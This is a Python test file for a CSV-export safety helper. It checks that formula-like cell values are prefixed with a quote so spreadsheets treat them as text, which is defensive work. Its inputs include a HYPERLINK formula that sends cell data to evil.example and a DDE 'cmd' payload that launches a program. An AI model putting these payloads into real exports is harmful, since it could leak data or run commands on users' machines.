"""Tests for spreadsheet formula neutralisation in CSV exports (run-3 #61)."""

import csv
import io

import pytest

from api.utils.csv_safety import csv_safe, csv_safe_row


class TestCsvSafe:
    @pytest.mark.parametrize(
        "value",
        [
            '=HYPERLINK("https://evil.example/?"&A2,"click")',
            "+1+1",
            "-2+3",
            "@SUM(A1:A2)",
            "\t=1+1",
            "\r=1+1",
            "=cmd|' /C calc'!A0",
        ],
    )
    def test_formula_like_strings_get_a_leading_quote(self, value: str):
        assert csv_safe(value) == "'" + value

    @pytest.mark.parametrize(
        "value",
        [
            "Lovely view from the top",
            "",
            "TQ 30000 80000",
            "Trig = pillar",  # '=' not at the start
            " =1+1",  # leading space: spreadsheets read this as text
        ],
    )
    def test_plain_strings_are_unchanged(self, value: str):
        assert csv_safe(value) == value

    @pytest.mark.parametrize("value", [-0.1, -3, 0, 51.5, None])
    def test_non_strings_are_unchanged(self, value):
        # Negative coordinates must stay numbers, not become text
        assert csv_safe(value) == value

    def test_row_is_neutralised_cell_by_cell(self):
        row = {"id": 1, "wgs_long": -0.1, "name": "@trig", "comment": "fine"}

        assert csv_safe_row(row) == {
            "id": 1,
            "wgs_long": -0.1,
            "name": "'@trig",
            "comment": "fine",
        }

    def test_round_trip_through_csv_writer(self):
        output = io.StringIO()
        writer = csv.DictWriter(output, fieldnames=["comment"])
        writer.writeheader()
        writer.writerow(csv_safe_row({"comment": "=1+1"}))

        rows = list(csv.DictReader(io.StringIO(output.getvalue())))
        assert rows[0]["comment"] == "'=1+1"
